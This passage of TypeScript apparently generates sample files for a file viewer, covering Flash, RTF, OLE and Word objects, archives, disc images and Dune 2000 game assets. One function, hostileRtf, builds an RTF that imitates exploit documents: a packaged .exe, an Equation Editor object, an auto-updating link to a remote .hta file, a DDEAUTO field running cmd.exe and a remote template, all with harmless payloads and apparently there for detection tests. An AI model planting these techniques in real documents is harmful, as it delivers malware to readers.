            swfTag(69, [0x00, 0, 0, 0]),
            swfTag(9, [0xff, 0xff, 0xff]),
            swfTag(64, [...u16(0), ...swfString('$1$ch$imeraChimeraChimera0')]),
            swfTag(65, [...u16(256), ...u16(15)]),
            swfTag(10, [...u16(1), ...u16(2), ...glyph]),
            swfTag(62, fontInfo),
            swfTag(11, textBody),
            swfTag(2, shape),
            swfTag(14, sound),
            swfTag(7, [...u16(4), 0x09, ...u16(3), ...u16(1), ...swfMatrix(0, 0), 0, 0x07, 0x00]),
            swfTag(17, [...u16(4), ...u16(0), ...u16(5), 0x00, ...u16(0), ...u16(0)]),
            swfTag(56, [...u16(1), ...u16(3), ...swfString('square')]),
            swfTag(39, [...u16(6), ...u16(2), ...swfTag(26, [0x06, ...u16(1), ...u16(3), ...swfMatrix(0, 0)]), ...swfTag(1, []), ...swfTag(1, []), ...swfTag(0, [])]),
            swfTag(59, [...u16(6), ...as2Actions()]),
            swfTag(45, [0x06, 0x36, ...u16(50)]),
            swfTag(19, samples.slice(0, 50).flatMap(s16)),
            swfTag(26, [0xa6, ...u16(1), ...u16(6), ...swfMatrix(400, 400), ...swfString('mc'), ...clipActions]),
            swfTag(4, [...u16(3), ...u16(2), ...swfMatrix(1000, 1000)]),
            swfTag(12, as2Actions()),
            swfTag(43, [...swfString('intro'), 1]),
            swfTag(1, []),
            swfTag(19, samples.slice(50).flatMap(s16)),
            swfTag(5, [...u16(3), ...u16(2)]),
            swfTag(1, []),
        ],
        { version: 8, frames: 2 }
    );
}

// ---- RTF ---------------------------------------------------------------------------------------------------------------

/** Bytes as RTF's hex: 64 digits a line. */
const rtfHex = (b: ArrayLike<number>) =>
    (
        Array.from(b, (v) => v.toString(16).padStart(2, '0'))
            .join('')
            .match(/.{1,64}/g) ?? []
    ).join('\r\n');

/** A class ID as a compound file stores it (the first three parts little-endian). */
function classBytes(id: string): number[] {
    const h = id.replace(/[{}-]/g, '');
    const b = Array.from({ length: 16 }, (_, i) => parseInt(h.slice(i * 2, i * 2 + 2), 16));
    return [b[3], b[2], b[1], b[0], b[5], b[4], b[7], b[6], ...b.slice(8)];
}

/**
 * An OLE 1.0 object as RTF's \objdata holds it ([MS-OLEDS] 2.2.4): version 0x0501, format 2 (embedded), the class name,
 * an empty topic and item (each a 32-bit length counting its zero, and the text), the native data's size and the data,
 * then a presentation of format 0 (none), as Word writes it.
 */
export function ole1Embedded(className: string, native: ArrayLike<number>): number[] {
    const string = (t: string) => (t ? [...u32(t.length + 1), ...text(t), 0] : u32(0));
    return [...u32(0x0501), ...u32(2), ...string(className), ...string(''), ...string(''), ...u32(native.length), ...Array.from(native), ...u32(0x0501), ...u32(0)];
}

/** A Package object's native data (Packager's layout): a file in an icon, its name, where it came from, and its bytes. */
export function packagedFile(name: string, path: string, data: ArrayLike<number>): number[] {
    const temp = `C:\\Users\\Public\\${name}`;
    return [...u16(2), ...text(name), 0, ...text(path), 0, ...u32(0x00030000), ...u32(temp.length + 1), ...text(temp), 0, ...u32(data.length), ...Array.from(data)];
}

/** A string after its length in bytes, its 0 counted ([MS-OLEDS] 2.1.4). */
const oleString = (t: string) => (t ? [...u32(t.length + 1), ...text(t), 0] : u32(0));

/** A \x01CompObj stream ([MS-OLEDS] 2.3.8), as Office writes it: a header with the class ID, the kind, clipboard format and ProgID, and no Unicode copies. */
export function compObj(kind: string, clipboard: string, program: string, classId: string): Uint8Array {
    const header = [...u16(1), ...u16(0xfffe), ...u32(0x0a03), ...u32(0xffffffff), ...classBytes(classId)];
    return bytes(header, oleString(kind), oleString(clipboard), oleString(program), u32(0x71b239f4), Array(12).fill(0));
}

/** A \x01Ole stream ([MS-OLEDS] 2.3.3): an embedded object's, or a linked one's, to `path` (a file moniker) and the part `item` of it. */
export function oleStream(link?: { path: string; item: string }): Uint8Array {
    if (!link) return bytes(u32(0x02000001), Array(16).fill(0));
    const file = [...classBytes('{00000303-0000-0000-C000-000000000046}'), ...u16(0), ...oleString(link.path), ...u16(0xffff), ...u16(0xdead), ...(Array(24).fill(0) as number[])];
    const item = [...classBytes('{00000304-0000-0000-C000-000000000046}'), ...oleString('!'), ...oleString(link.item)];
    const both = [...classBytes('{00000309-0000-0000-C000-000000000046}'), ...u32(2), ...file, ...item];
    const times = Array.from({ length: 3 }, () => [...u32(0x26444ef0), ...u32(0x01c8afc8)]).flat();
    return bytes(u32(0x02000001), u32(1), u32(1), Array(12).fill(0), u32(both.length + 4), both, u32(0xffffffff), classBytes('{00020820-0000-0000-C000-000000000046}'), u32(0), u32(0xffffffff), times);
}

/** A \x02OlePres000 stream ([MS-OLEDS] 2.3.4) holding a bitmap without its file header (CF_DIB). */
export function olePicture(dib: ArrayLike<number>, width: number, height: number): Uint8Array {
    return bytes(u32(0xffffffff), u32(8), u32(4), u32(1), u32(0xffffffff), u32(2), u32(0), u32(width), u32(height), u32(dib.length), Array.from(dib));
}

/**
 * A Word 6.0 document with three objects: a Paintbrush picture from before OLE 2 (its bitmap in \x01Ole10Native, the name
 * of the part copied, and Word's note about it), a text file packaged in an icon with the picture shown for it, and a
 * link to a range of cells in a workbook.
 */
export function objectsDocument(): Uint8Array {
    const native = (data: ArrayLike<number>) => bytes(u32(data.length), Array.from(data));
    const picture = bitmap(24);
    return word6Document([
        {
            name: '_1001',
            items: [
                { name: '\x01CompObj', data: compObj('Paintbrush Picture', 'PBrush', 'PBrush', '{0003000A-0000-0000-C000-000000000046}') },
                { name: '\x01Ole', data: oleStream() },
                { name: '\x01Ole10Native', data: native(picture) },
                { name: '\x01Ole10ItemName', data: Uint8Array.from(oleString('0 0 16 16')) },
                { name: '\x03ObjInfo', data: bytes(u16(0x0080), u16(3)) },
            ],
        },
        {
            name: '_1002',
            items: [
                { name: '\x01CompObj', data: compObj('Package', 'Package', 'Package', '{0003000C-0000-0000-C000-000000000046}') },
                { name: '\x01Ole', data: oleStream() },
                { name: '\x01Ole10Native', data: native(packagedFile('notes.txt', 'C:\\Documents\\notes.txt', text('A file in an icon.\r\n'))) },
                { name: '\x02OlePres000', data: olePicture(picture.slice(14), 635, 635) },
                { name: '\x03ObjInfo', data: bytes(u16(0x0040), u16(3), u16(0)) },
            ],
        },
        {
            name: '_1003',
            items: [
                { name: '\x01Ole', data: oleStream({ path: 'C:\\Documents\\budget.xls', item: 'Sheet1!R1C1:R4C3' }) },
                { name: '\x03ObjInfo', data: bytes(u16(0x0010), u16(3), u16(0)) },
            ],
        },
    ]);
}

/** A link object (OLE2Link) to `url`: a compound file of that class, its \x01Ole stream holding a URL moniker. */
export function linkObject(url: string): Uint8Array {
    const moniker = [...classBytes('{79EAC9E0-BAF9-11CE-8C82-00AA004BA90B}'), ...u32((url.length + 1) * 2), ...Array.from(url, (c) => u16(c.charCodeAt(0))).flat(), 0, 0];
    const ole = [...u32(0x02000001), ...u32(1), ...u32(0), ...u32(0), ...u32(0), ...u32(0), ...u32(moniker.length + 4), ...moniker];
    return compoundFile([{ name: '\x01Ole', data: Uint8Array.from(ole) }], classBytes('{00000300-0000-0000-C000-000000000046}'));
}

/** RTF's control words for an object: \object, its kind, its class, its data in hex (with `extra` mixed in), and what it shows. */
const rtfObject = (className: string, data: ArrayLike<number>, { words = '\\objemb', classText = className, extra = '' } = {}) =>
    `{\\object${words}{\\*\\objclass ${classText}}\\objw480\\objh480{\\*\\objdata ${extra}${rtfHex(data)}}{\\result {\\fs20 [${className}]}}}`;

/**
 * An RTF document, as Word 97 would write one: fonts (Times New Roman, Arial, Courier New, Symbol), colors, information,
 * the program that wrote it; paragraphs in bold, italic, underline, colors and sizes, centered and indented; text in
 * code page 1252 (\'e9) and in Unicode (\u, with a fallback), a bullet in the Symbol font; a table of two rows; a PNG
 * picture and a metafile; a link; a Paintbrush object (a bitmap); and a footer and hidden text, which aren't shown.
 */
export function rtfDocument(): Uint8Array {
    const picture = png(8, 8, (x, y) => [x * 32, y * 32, 128]);
    const bmp = bitmap(24);
    const doc = [
        '{\\rtf1\\ansi\\ansicpg1252\\deff0',
        '{\\fonttbl{\\f0\\froman\\fcharset0 Times New Roman;}{\\f1\\fswiss\\fcharset0 Arial;}{\\f2\\fmodern\\fcharset0 Courier New;}{\\f3\\ftech\\fcharset2 Symbol;}}',
        '{\\colortbl;\\red0\\green0\\blue0;\\red192\\green0\\blue0;\\red0\\green0\\blue192;}',
        '{\\*\\generator Chimera sample;}',
        '{\\info{\\title Chimera sample}{\\author Chimera}{\\creatim\\yr1997\\mo4\\dy23\\hr14\\min2}}',
        '{\\footer \\pard\\qc Page {\\field{\\*\\fldinst PAGE}{\\fldrslt 1}}\\par}',
        '\\pard\\qc\\sa240\\f1\\fs36\\b Chimera sample document\\b0\\par',
        '\\pard\\fs24 Plain, {\\b bold}, {\\i italic}, {\\ul underlined}, {\\cf2 red} and {\\f2 monospaced} text.\\par',
        "\\pard\\li720 Caf\\'e9, na\\u239?ve, and a dash\\u8212-done.{\\v  Hidden text.}\\par",
        "\\pard{\\f3\\'b7}\\tab A bullet in the Symbol font.\\par",
        '\\trowd\\cellx2880\\cellx5760\\pard\\intbl One\\cell Two\\cell\\row',
        '\\trowd\\cellx2880\\cellx5760\\pard\\intbl Three\\cell Four\\cell\\row',
        `\\pard A picture: {\\pict\\pngblip\\picw8\\pich8\\picwgoal240\\pichgoal240 ${rtfHex(picture)}}\\par`,
        // A metafile as RTF keeps one: without the header a .wmf file has, its size beside it.
        `\\pard A drawing: {\\pict\\wmetafile8\\picw7620\\pich5080\\picwgoal4320\\pichgoal2880 ${rtfHex(wmfPicture().subarray(22))}}\\par`,
        '\\pard A link: {\\field{\\*\\fldinst HYPERLINK "https://example.com/"}{\\fldrslt {\\ul\\cf3 example.com}}}.\\par',
        `\\pard A bitmap object: ${rtfObject('PBrush', ole1Embedded('PBrush', bmp))}\\par`,
        '}',
    ].join('\r\n');
    return Uint8Array.from(text(doc + '\r\n'));
}

/**
 * An RTF document built to do what exploit documents do: a header Word accepts but filters may not ("{\\rtf\\ansi"),
 * a Package holding a program, an Equation Editor object calling itself a Word document, a link object to a web
 * address that updates itself, control words hidden in an object's hex, a DDEAUTO field, a picture fetched from a
 * server, a template from a web address, and bytes after its end.
 */
export function hostileRtf(): Uint8Array {
    const pkg = ole1Embedded('Package', packagedFile('invoice.exe', 'C:\\Temp\\invoice.exe', text('Not a program: a test.')));
    const equation = ole1Embedded('Word.Document.8', compoundFile([{ name: 'Equation Native', data: Uint8Array.from([0x1c, 0, 0, 0]) }], classBytes('{0002CE02-0000-0000-C000-000000000046}')));
    const link = ole1Embedded('OLE2Link', linkObject('http://192.0.2.1/test.hta'));
    const doc = [
        '{\\rtf\\ansi{\\*\\template http://192.0.2.1/template.dotm}',
        `\\pard Packaged: ${rtfObject('Package', pkg, { extra: '\\bliss ' })}\\par`,
        `\\pard Equation: ${rtfObject('Word.Document.8', equation)}\\par`,
        `\\pard Link: ${rtfObject('OLE2Link', link, { words: '\\objautlink\\objupdate' })}\\par`,
        '\\pard {\\field{\\*\\fldinst DDEAUTO c:\\\\\\\\windows\\\\\\\\system32\\\\\\\\cmd.exe "/k echo test"}{\\fldrslt x}}\\par',
        '\\pard {\\field{\\*\\fldinst INCLUDEPICTURE "http://192.0.2.1/pixel.png" \\\\d}{\\fldrslt }}\\par',
        '}',
    ].join('\r\n');
    return Uint8Array.from([...text(doc), ...text('\r\nAfter the end: Word never reads this.\r\n')]);
}

/**
 * A Markdown document with each thing the reader shows: headings both ways, emphasis, lists in lists, a task list, a
 * quote and a notice, code, a table, links by address and by label, a picture, HTML, a footnote, and a comment that
 * doesn't show. `more` is added to its end.
 */
export function markdownDocument(more = ''): Uint8Array {
    return Uint8Array.from(
        text(`---
title: Sample
---

# A sample document

It has **bold**, *italic*, ~~struck out~~ and \`code\` in one paragraph,
written over two lines.

Lists
-----

- First
- Second
  1. One inside it
  2. Another
- Third, with code:

      indented by six

- [x] Done
- [ ] To do

> A quote, with a [link](https://example.com/page "Its title").

> [!NOTE]
> A notice, as GitHub shows one.

## Code and tables

\`\`\`js
const answer = 6 * 7; // 42
\`\`\`

| Name | Size | Kind |
| :--- | ---: | :--: |
| One | 1,024 | file |
| Two \\| half | 2 | *folder* |

A [label][home] can stand for an address, and https://example.com is a link as it is.[^1]

![A castle](castle.png)

<p align="center">HTML, with <b>bold</b> and H<sub>2</sub>O &copy; 2027</p>

<!-- A comment: it isn't on the page. -->

***

[home]: https://example.com/ "Home"
[^1]: A footnote, shown at the end.
${more}`)
    );
}

export function samples(): Sample[] {
    const card = testCard();
    const card4 = pack4(card);
    const down = Uint8Array.from({ length: 32000 }, (_, k) => card4[(k % 200) * 160 + Math.floor(k / 200)]);
    const tone = tone8(1100);
    const ima = Array.from({ length: 64 }, (_, i) => ((i * 7) & 0x0f) | (((i * 3 + 5) & 0x0f) << 4));
    const out: Sample[] = [
        { name: 'cps-none.cps', format: 'cps', about: 'CPS picture, uncompressed, with its palette', data: cps(0, card) },
        { name: 'cps-lzw12.cps', format: 'cps', about: 'CPS picture, LZW with 12-bit codes', data: cps(1, lzw(card, 12)) },
        { name: 'cps-lzw14.cps', format: 'cps', about: 'CPS picture, LZW with 14-bit codes', data: cps(2, lzw(card, 14)) },
        { name: 'cps-rle.cps', format: 'cps', about: 'CPS picture, Westwood RLE', data: cps(3, rle(card)) },
        { name: 'cps-lcw.cps', format: 'cps', about: 'CPS picture, LCW (as literal copies), using the game palette', data: cps(4, lcwLiterals(card), { pal: [] }) },
        { name: 'cps-amiga.cps', format: 'cps', about: 'CPS picture as the Amiga stores it: five bit planes, a 32-color palette', data: cps(0, planes(card), { size: 40000, pal: amigaPalette() }) },
        { name: 'cmp-type1.cmp', format: 'cmp', about: 'CMP picture: 16 colors, RLE across the rows', data: cmp(1, rle(card4, true)) },
        { name: 'cmp-type2.cmp', format: 'cmp', about: 'CMP picture: 16 colors, RLE down each column', data: cmp(2, rle(down, true)) },
        { name: 'cmp-type3.cmp', format: 'cmp', about: 'CMP picture: 256 colors, LZW with 12-bit codes', data: cmp(3, lzw(card, 12)) },
        { name: 'cmp-type4.cmp', format: 'cmp', about: 'CMP picture: 256 colors, RLE', data: cmp(4, rle(card)) },
        { name: 'cmp-type6.cmp', format: 'cmp', about: 'CMP picture: 256 colors, LZW with 14-bit codes', data: cmp(6, lzw(card, 14)) },
        { name: 'icn-dune2.icn', format: 'icn-d2', about: 'Dune II map tiles: 8 tiles, two palettes (one with see-through edges)', data: icn() },
        { name: 'icon-dune2.map', format: 'icon-map', about: 'Dune II ICON.MAP: the 26 groups the game reads, of icn-dune2.icn’s tiles', data: iconMap() },
        { name: 'wsa-cnc.wsa', format: 'wsa', about: 'WSA animation, the C&C header: a square moving across', data: wsa('cnc') },
        { name: 'wsa-dune2-100.wsa', format: 'wsa', about: 'WSA animation, Dune II 1.00’s header', data: wsa('dune2-100') },
        { name: 'wsa-dune2-107.wsa', format: 'wsa', about: 'WSA animation, Dune II 1.07’s header', data: wsa('dune2-107') },
        {
            name: 'voc-pcm8.voc',
            format: 'voc',
            about: 'VOC sound: an 8-bit tone, a silence, a text block',
            data: voc([
                [1, [165, 0, ...tone]],
                [3, [...u16(499), 165]],
                [5, [...text('made by Chimera'), 0]],
            ]),
        },
        { name: 'voc-adpcm4.voc', format: 'voc', about: 'VOC sound: Creative 4-bit ADPCM', data: voc([[1, [165, 1, 128, ...ima]]]) },
        {
            name: 'aud-pcm8.aud',
            format: 'aud',
            about: 'AUD sound: plain 8-bit PCM in two chunks',
            data: aud(11025, 0, 0, [
                [tone.slice(0, 512), 512],
                [tone.slice(512, 1024), 512],
            ]),
        },
        { name: 'aud-ima.aud', format: 'aud', about: 'AUD sound: IMA ADPCM, 16-bit out', data: aud(22050, 2, 99, [[ima, ima.length * 4]]) },
        { name: 'wav-pcm8.wav', format: 'wav', about: 'WAV sound: 8-bit PCM', data: wav(11025, tone) },
        { name: 'fnt-ra2-map.fnt', format: 'fnt-ts', about: 'RA2 map editor font (FoNt), the letters of CHIMERA', data: foNt() },
        { name: 'fnt-nox.fnt', format: 'fnt-ts', about: 'Nox font (tNoF), the letters of CHIMERA', data: tNoF() },
        {
            name: 'icon.ico',
            format: 'ico',
            about: 'Windows icon at three sizes: 16 × 16 in 16 colors, 32 × 32 with its own transparency, and 48 × 48 as a PNG',
            data: iconFile([
                { image: iconDib(), width: 16, height: 16, colors: 16, bits: 4 },
                { image: iconDib32(), width: 32, height: 32, bits: 32 },
                { image: png(48, 48, (x, y) => [x * 5, 255 - y * 5, 128]), width: 48, height: 48, bits: 32 },
            ]),
        },
        {
            name: 'cursor.cur',
            format: 'ico',
            about: 'Windows cursor: a 32 × 32 arrow in 2 colors, its hot spot at the tip',
            data: iconFile([{ image: cursorDib(), width: 32, height: 32, colors: 2, planes: 0, bits: 0 }], 2),
        },
        { name: 'cursor.ani', format: 'ani', about: 'Animated cursor: two frames (an arrow, a fading disc) in three steps of their own times and order, with a title', data: animatedCursor() },
        { name: 'video.avi', format: 'avi', about: 'AVI video: Microsoft RLE frames, one drawn over the last, a palette change, an empty frame, 8-bit sound, an index', data: aviVideo() },
        {
            name: 'silence.ogg',
            format: 'ogg',
            about: 'Ogg with Vorbis sound: half a second of silence in short and long blocks, with the smallest setup that has a bit of everything',
            data: oggVorbis(),
        },
        { name: 'tone.ogg', format: 'ogg', about: 'Ogg with FLAC sound: half a second of 440 Hz in two uncompressed frames, with tags that run over two pages', data: oggFlac() },
        { name: 'bitmap-rle8.bmp', format: 'bmp', about: 'Windows bitmap, run-length compressed (RLE8): the test card in runs and stretches of colors as they are', data: rleBitmap(8) },
        { name: 'bitmap-rle4.bmp', format: 'bmp', about: 'Windows bitmap, run-length compressed (RLE4): the test card, two colors to a byte', data: rleBitmap(4) },
        {
            name: 'word6.doc',
            format: 'cfb',
            about: 'Word 6.0 document in a compound file: its text in one stretch, a field, summary information, an embedded object’s storage',
            data: word6Document(),
        },
        {
            name: 'objects.doc',
            format: 'cfb',
            about: 'Word 6.0 document with objects: a Paintbrush bitmap from before OLE 2, a text file packaged in an icon with its picture, and a link to cells of a workbook',
            data: objectsDocument(),
        },
        {
            name: 'word97.doc',
            format: 'cfb',
            about: 'Word 97 document in a compound file: its text in two pieces, one in code page 1252 and one in UTF-16, the first bold in Arial',
            data: word97Document(),
        },
        {
            name: 'workbook.xls',
            format: 'cfb',
            about: 'Excel 97 workbook in a compound file: a font, a date format, cell formats, shared strings (two in UTF-16), a sheet with text, numbers, a date, TRUE, an error and a formula',
            data: excelWorkbook(),
        },
        {
            name: 'formulas.xls',
            format: 'cfb',
            about: 'Excel 97 workbook with formulas: one that three cells share, an array formula, one that gives text, a list of values, a name, and a cell of another sheet',
            data: formulasWorkbook(),
        },
        {
            name: 'macros.doc',
            format: 'cfb',
            about: 'Word 97 document with a VBA macro project: its dir stream and two modules’ source compressed, one only the attributes Office writes, one with code',
            data: macroDocument(),
            warnings: [
                'It has macros: “Module1” holds code, which the program that opens it may run, if it’s allowed to. The source is shown under Preview, and under Contents as .bas and .cls files.',
            ],
        },
        {
            name: 'presentation.ppt',
            format: 'cfb',
            about: 'PowerPoint 97 presentation saved twice: two slides, notes, a comment, a link, a picture, an embedded workbook and a macro project',
            data: presentation(),
            warnings: [
                'It has macros: “Module1” holds code, which the program that opens it may run, if it’s allowed to. The source is shown under Preview, and under Contents as .bas and .cls files.',
            ],
        },
        {
            name: 'message.msg',
            format: 'cfb',
            about: 'Outlook message: its properties in UTF-16, a recipient, a text file attached, the body as text and as RTF compressed with LZFu',
            data: outlookMessage(),
        },
        {
            name: 'winmail.dat',
            format: 'tnef',
            about: 'TNEF stream: the sender, subject, date and a recipient as attributes, the properties with RTF compressed with LZFu and two named ones, a text file and a message attached',
            data: tnefFile(),
        },
        { name: 'document.rtf', format: 'rtf', about: 'RTF document: fonts, colors, formatting, Unicode, a Symbol bullet, a table, a PNG picture, a link, a Paintbrush object', data: rtfDocument() },
        {
            name: 'video.flv',
            format: 'flv',
            about: 'Flash Video: onMetaData with an index of its key frames, three Screen Video frames (key, one block changed, key), 16-bit PCM sound',
            data: flashVideo(),
        },
        {
            name: 'movie.swf',
            format: 'swf',
            about: 'Flash movie in ActionScript 3: shapes (a gradient, a curve, a bitmap fill), a font with kerning and alignment zones, a text and a text field, a sound, a morph shape, a sprite, a button with a filter, a class in ABC, objects placed with filters',
            data: flashMovie(),
        },
        {
            name: 'movie-as2.swf',
            format: 'swf',
            about: 'Flash movie in ActionScript 2: a DefineFont font and its info, a text, a button with an action and a sound, a sprite and its init actions, streaming sound, clip actions, actions with a constant pool',
            data: flashMovieAs2(),
        },
        {
            name: 'save-as2.sol',
            format: 'sol',
            about: 'Flash shared object from ActionScript 2, in AMF0: every type, a typed object, a sparse array, a dated time zone, an object referring to itself',
            data: as2SharedObject(),
        },
        {
            name: 'save-as3.sol',
            format: 'sol',
            about: 'Flash shared object from ActionScript 3, in AMF3: every type, a class described once and used again, strings and objects by reference, vectors, a dictionary, a byte array',
            data: as3SharedObject(),
        },
        { name: 'cabinet.cab', format: 'cab', about: 'Microsoft cabinet: a folder stored, a folder in MSZIP whose second block reaches back into the first, checksums', data: cabinet() },
        {
            name: 'cabinet-lzx.cab',
            format: 'cab',
            about: 'Microsoft cabinet in LZX: verbatim, aligned offset and uncompressed blocks, CALLs translated, repeats across blocks',
            data: packedCabinet('LZX'),
        },
        { name: 'cabinet-quantum.cab', format: 'cab', about: 'Microsoft cabinet in Quantum: every kind of repeat, its models put in order, repeats across blocks', data: packedCabinet('Quantum') },
        {
            name: 'cabinet-signed.cab',
            format: 'cab',
            about: 'Microsoft cabinet, signed: the same files, an Authenticode signature after it that its header points to',
            data: cabinet({ signed: true }),
        },
        {
            name: 'certificate-v1.cer',
            format: 'x509',
            about: 'X.509 certificate, version 1: no version written, no extensions, as the first roots were',
            data: Uint8Array.from(certificate({ v1: true })),
        },
        {
            name: 'certificates.spc',
            format: 'pkcs7',
            about: 'A bag of certificates: PKCS #7 signed data alone with two certificates and no signer, as Internet Explorer 3 keeps one',
            data: certificateBag(),
        },
        {
            name: 'archive.meg',
            format: 'meg',
            about: 'Petroglyph MEG archive, version 3 (as the Remastered Collection’s): three of these, records sorted by the CRC-32 of each name',
            data: megSample([
                ['DATA\\ART\\TEXTURES\\PALETTE.PAL', palette6()],
                ['DATA\\AUDIO\\TONE.WAV', wav(11025, tone8(2205))],
                ['DATA\\XML\\README.TXT', Uint8Array.from(text('A sample MEG made by Chimera.\r\n'))],
            ]),
        },
        {
            name: 'archive-encrypted.meg',
            format: 'meg',
            about: 'Petroglyph MEG archive, version 3, encrypted as Grey Goo’s are (AES-128, its key): the same three files',
            data: megSample(
                [
                    ['DATA\\ART\\TEXTURES\\PALETTE.PAL', palette6()],
                    ['DATA\\AUDIO\\TONE.WAV', wav(11025, tone8(2205))],
                    ['DATA\\XML\\README.TXT', Uint8Array.from(text('A sample MEG made by Chimera.\r\n'))],
                ],
                { encrypt: true }
            ),
        },
        {
            name: 'sprite.zip',
            format: 'zip',
            about: 'A sprite as the C&C Remastered Collection keeps one: three cropped TGA frames of a growing disc, each with a .meta placing it in the 32 × 24 frame',
            data: spriteZip(),
        },
        { name: 'texture-dxt1.dds', format: 'dds', about: 'DDS texture, DXT1 (BC1): the test card at 64 × 64, with every mipmap level down to 1 × 1', data: ddsSample('DXT1') },
        { name: 'texture-dxt5.dds', format: 'dds', about: 'DDS texture, DXT5 (BC3): the test card fading in from left to right, with its mipmaps', data: ddsSample('DXT5') },
        { name: 'texture-bgra.dds', format: 'dds', about: 'DDS texture, uncompressed 32-bit BGRA by its masks: the test card fading out downward, with its mipmaps', data: ddsSample() },
        { name: 'picture.tga', format: 'tga', about: 'TGA picture: the test card, 24-bit, uncompressed, rows from the bottom, an image ID', data: tgaSample('plain') },
        {
            name: 'picture-rle.tga',
            format: 'tga',
            about: 'TGA 2.0 picture: the test card with a checkered alpha, 32-bit, run-length encoded, rows from the top, with an extension area, a postage stamp and the footer',
            data: tgaSample('rle'),
        },
        { name: 'picture-16.pcx', format: 'pcx', about: 'PCX picture: 16 colors in 4 planes of a bit each, as an EGA program kept them, its colors in the header', data: pcxSample('planes') },
        { name: 'picture-256.pcx', format: 'pcx', about: 'PCX picture: 256 colors, its palette at the end', data: pcxSample('256') },
        { name: 'font-dune2000.fnt', format: 'fnt-d2k', about: 'Dune 2000 font: the letters of CHIMERA at their own codes, the leftover addresses as zeros', data: dune2000Font() },
        { name: 'graphics-dune2000.r8', format: 'r8', about: 'Dune 2000 graphics: frames with their own palette, the last one’s, 16-bit colors and the game’s palette', data: dune2000Graphics() },
        {
            name: 'map-dune2000.map',
            format: 'map-d2k',
            about: 'Dune 2000 map: 4 × 3 cells with spice, a start, a bloom, a building, units and a special number that places nothing',
            data: dune2000Map(),
        },
        {
            name: 'graphics-dune2000-placed.r8',
            format: 'r8',
            about: 'Dune 2000 graphics with positions on the screen before every third entry, as the sidebar’s labeled parts (UI_ENG.R8) have: two buttons of three frames, the second at (0, 0)',
            data: dune2000Graphics([
                { width: 4, height: 4, pixels: indexes16(32), position: [600, 380] },
                { width: 4, height: 4, pixels: indexes16(48) },
                { width: 4, height: 4, pixels: indexes16(64) },
                { width: 2, height: 2, pixels: [40, 41, 42, 43], position: [0, 0] },
                { width: 2, height: 2, pixels: [44, 45, 46, 47] },
                { width: 2, height: 2, pixels: [48, 49, 50, 51] },
            ]),
        },
        { name: 'font-map-dune2000.bin', format: 'font-map-d2k', about: 'Dune 2000 character map (FONT.BIN): ASCII as itself, é and É moved, the rest the space', data: dune2000FontMap() },
        { name: 'word-filter-dune2000.cfg', format: 'word-filter-d2k', about: 'Dune 2000 word filter (NL.CFG), of harmless words, each byte raised by 10', data: dune2000WordFilter() },
        { name: 'sound-dune2000.rs', format: 'sound-rs', about: 'Dune 2000 SOUND.RS: two WAV files', data: dune2000SoundRs() },
        { name: 'tileatr-dune2000.bin', format: 'tileatr-d2k', about: 'Dune 2000 tile attributes: crossing, building and ground varying with the tile, one hint', data: dune2000TileAttributes() },
        { name: 'tiledata-dune2000.bin', format: 'tiledata-d2k', about: 'Dune 2000 TILEDATA.BIN: a wall, light infantry, a sandworm and a misc object', data: dune2000TileData() },
        { name: 'speed-dune2000.bin', format: 'speed-d2k', about: 'Dune 2000 SPEED.BIN: 8 grounds slowing infantry, tracked and wheeled units, not aircraft', data: dune2000Speed() },
        { name: 'armour-dune2000.bin', format: 'armour-d2k', about: 'Dune 2000 ARMOUR.BIN: 2 warheads against 2 armor types', data: dune2000Armour() },
        { name: 'templates-dune2000.bin', format: 'templates-d2k', about: 'Dune 2000 Templates.bin: two units, two buildings, a weapon and an explosion', data: dune2000Templates() },
        { name: 'mission-dune2000.mis', format: 'mission-d2k', about: 'Dune 2000 mission: Atreides against Harkonnen, and a message after 100 ticks', data: dune2000Script() },
        { name: 'vars.bin', format: 'vars-d2k', about: 'Dune 2000 VARS.BIN: spice worth 100 a load', data: dune2000Vars() },
        { name: 'techpos.bin', format: 'techpos-d2k', about: 'Dune 2000 TECHPOS.BIN: one unit to start with', data: dune2000Techpos() },
        { name: 'colours.bin', format: 'house-colors-d2k', about: 'Dune 2000 COLOURS.BIN: 16 shades for each house', data: dune2000HouseColors() },
        { name: 'builexp-dune2000.bin', format: 'builexp-d2k', about: 'Dune 2000 BUILEXP.BIN: building 0 smokes and burns from two places', data: dune2000BuildingExplosions() },
        { name: 'circles-dune2000.bin', format: 'circles-d2k', about: 'Dune 2000 CIRCLES.BIN: sight circles of radius 0 to 7', data: dune2000Circles() },
        { name: 'shading-dune2000.res', format: 'shading-d2k', about: 'Dune 2000 PALETTE.RES’s layout: three tables, the first changing nothing', data: dune2000ShadingTables() },
        { name: 'font-palette-dune2000.fpl', format: 'fpl-d2k', about: 'Dune 2000 FONTCOL.FPL: see-through, black, then reds', data: dune2000FontPalette() },
        { name: 'colors-dune2000.uib', format: 'ui-colors-d2k', about: 'Dune 2000 COLOURS.UIB: three named colors', data: dune2000UiColors() },
        { name: 'menus-dune2000.uib', format: 'menus-d2k', about: 'Dune 2000 MENUS.UIB: two menus and their layouts', data: dune2000Menus() },
        { name: 'campaign-dune2000.uib', format: 'campaign-d2k', about: 'Dune 2000 CAMPAIGN.UIB: the Atreides’ first mission, a1v1 or a1v2', data: dune2000Campaign() },
        { name: 'file.txt.gz', format: 'gzip', about: 'gzip: a short text, its name and time kept, one back-reference', data: gzipFile() },
        {
            name: 'shortcut.lnk',
            format: 'lnk',
            about: 'Windows shortcut: Notepad opening readme.txt, with the ID list, link info, strings, a tracker block, a known folder and an app’s ID',
            data: windowsShortcut({ blocks: SHORTCUT_BLOCKS }),
        },
        { name: 'shortcut-95.lnk', format: 'lnk', about: 'Windows shortcut as Windows 95 makes one: 8-bit strings, and nothing after them', data: windowsShortcut({ old: true }) },
        { name: 'disc.iso', format: 'iso', about: 'ISO 9660 disc image: Joliet names, a folder, two files, and an El Torito boot image', data: isoImage() },
        {
            name: 'disc-rockridge.iso',
            format: 'iso',
            about: 'ISO 9660 disc image with Rock Ridge: Unix names, modes and dates, a symbolic link, and a file with extended attributes',
            data: isoRockRidge(),
        },
        {
            name: 'disc-xa.iso',
            format: 'iso',
            about: 'Disc image (ISO 9660) with CD-ROM XA’s attributes, as a PlayStation disc has: a folder and a text file',
            data: isoRockRidge({ rockRidge: false, xa: true }),
        },
        {
            name: 'disc-raw.bin',
            format: 'cd-raw',
            about: 'Raw CD image (2,352 bytes per sector): the CD-ROM XA disc above in mode 2, then a tenth of a second of audio',
            data: rawDisc(isoRockRidge({ rockRidge: false, xa: true }), { xa: true, audio: 8 }),
        },
        { name: 'disc-raw.cue', format: 'cue', about: 'Cue sheet for the raw CD image above: its data track, then its audio after a gap', data: cueSheet() },
